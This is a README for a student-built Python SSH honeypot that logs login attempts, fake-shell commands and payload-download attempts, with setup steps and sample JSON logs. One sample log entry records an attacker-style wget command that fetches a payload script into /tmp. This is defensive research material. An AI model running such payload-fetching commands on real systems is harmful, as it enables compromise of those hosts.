# SSH Honeypot

A low-interaction SSH honeypot built from scratch in Python using `paramiko`, designed to capture and log unauthorized access attempts, attacker commands, and payload-delivery attempts against a fake SSH service.

Built as a final project for a cybersecurity engineering course, alongside CompTIA Security+ exam preparation.

## What it does

The honeypot presents itself as a real OpenSSH server. It completes a genuine SSH handshake (real key exchange, real encryption) using `paramiko`, but never grants real system access — instead, it logs everything an attacker does and, after a configurable number of failed login attempts, drops them into a fake shell that logs every command they run.

## Architecture

SSH is layered into three protocols (RFC 4251–4254), and this project's structure follows that layering directly:

| Layer | SSH Protocol | Where it lives |
|---|---|---|
| Transport | SSH-TRANS (banner exchange, key exchange, encryption) | `main.py`, via `paramiko.Transport` |
| Authentication | SSH-AUTH (credential harvesting) | `server.py` — `HoneypotServer.check_auth_password` |
| Connection | SSH-CONN (fake interactive shell) | `main.py` — `handle_shell()` |

```
honeypot_ssh/
├── main.py            # TCP listener, transport setup, fake shell loop
├── server.py           # paramiko ServerInterface — auth handling, session tracking
├── fake_shell.py        # canned command responses, payload-URL extraction
├── logger.py            # structured JSON event logging
├── bruteforce.py         # per-IP attempt tracking and alerting
└── keys/
    └── host_key          # generated RSA host key (not committed)
```

## Features

- **Real SSH handshake** — uses `paramiko` to negotiate real key exchange and encryption, so the honeypot is indistinguishable from a real server at the protocol level (confirmed against `nmap -sV` service detection)
- **Credential harvesting** — every username/password attempt is logged with source IP, port, and timestamp
- **Session correlation** — each connection gets a unique session ID, so multiple auth attempts and shell commands from the same attacker are grouped together in the logs
- **Fake interactive shell** — after a configurable number of failed attempts, the "attacker" is let into a fake shell that responds to common recon commands (`whoami`, `id`, `uname -a`, `cat /etc/passwd`, etc.) with canned but realistic output
- **Command logging** — every command typed in the fake shell is logged verbatim, tied to its session
- **Payload-delivery detection** — `wget`/`curl` commands are parsed to extract the target URL and destination filename, logged as a distinct event type
- **Brute-force detection** — tracks attempt frequency per source IP within a rolling time window and raises an alert event when a threshold is crossed

## Design decisions

**Payload capture scope.** The honeypot detects and logs `wget`/`curl` attempts (URL, destination, full command) rather than actually fetching the linked file. Real payload capture requires dedicated, disposable sandbox infrastructure (e.g., CAPE, Cuckoo) with per-sample VM snapshotting and revert — bolting live malware download onto a persistent honeypot host introduces containment risk disproportionate to the value for this project's scope. I explored what proper network isolation for this would look like (a NAT'd, firewall-segmented libvirt network separate from the honeypot's own lab network) as a side investigation, but deliberately scoped it out of the shipped feature set.

**Session IDs over flat logs.** Early versions logged each auth attempt and command as an independent line. Grouping them by session ID turned out to matter more than expected — a single attacker's *sequence* of actions (e.g., three password guesses, then `whoami`, then a `wget` attempt) tells a more useful story than isolated events.

**JSON Lines logging format.** Each log event is a single JSON object per line (JSONL), rather than one large JSON array — this allows the log file to be appended to indefinitely without rewriting the whole file, and lets standard tools (`jq`, `grep`) process it line-by-line.

**Accept-after-N-attempts.** The honeypot doesn't accept every login instantly — it waits for a configurable number of failed attempts (`MAX_ATTEMPTS_BEFORE_SUCCESS` in `server.py`) before letting a session into the fake shell. This mimics a weak/guessed password being found rather than every login magically succeeding, and produces more realistic session data.

## Setup

```bash
git clone <repo-url>
cd honeypot_ssh
python3 -m venv venv
source venv/bin/activate
pip install paramiko
python3 main.py
```

The honeypot listens on port 2222 by default (avoids requiring root). Connect with:

```bash
ssh -p 2222 anyuser@localhost
```

A host key is generated automatically on first run and saved to `keys/host_key` (not committed to this repo).

## Sample log output

```json
{"event": "auth_attempt", "session_id": "a1b2c3d4-...", "timestamp": "2026-08-18T15:50:30Z", "src_ip": "127.0.0.1", "src_port": 45684, "username": "admin", "password": "password123", "accepted": false}
{"event": "auth_attempt", "session_id": "a1b2c3d4-...", "timestamp": "2026-08-18T15:50:34Z", "src_ip": "127.0.0.1", "src_port": 45684, "username": "admin", "password": "toor", "accepted": true}
{"event": "command", "session_id": "a1b2c3d4-...", "timestamp": "2026-08-18T15:51:02Z", "src_ip": "127.0.0.1", "src_port": 45684, "command": "whoami"}
{"event": "command", "session_id": "a1b2c3d4-...", "timestamp": "2026-08-18T15:51:10Z", "src_ip": "127.0.0.1", "src_port": 45684, "command": "wget http://example.com/payload.sh -O /tmp/x.sh"}
{"event": "payload_fetch_attempt", "session_id": "a1b2c3d4-...", "timestamp": "2026-08-18T15:51:10Z", "src_ip": "127.0.0.1", "src_port": 45684, "tool": "wget", "url": "http://example.com/payload.sh", "destination": "/tmp/x.sh"}
{"event": "bruteforce_alert", "timestamp": "2026-08-18T15:52:00Z", "src_ip": "203.0.113.7", "attempt_count": 5, "window_seconds": 60}
```

## What I'd do differently

- Add a real database backend (SQLite) instead of a flat JSONL file, for easier querying at scale
- Support multiple concurrent fake host key identities to make fingerprinting harder
- Add a lightweight web dashboard summarizing captured sessions
- Expand the fake shell's command set and add slightly more realistic timing/output variation

## Disclaimer

This project is for educational purposes. Running honeypots on networks you don't control, or exposing them to the public internet, may have legal implications depending on your jurisdiction — this project was developed and tested exclusively on an isolated local lab network.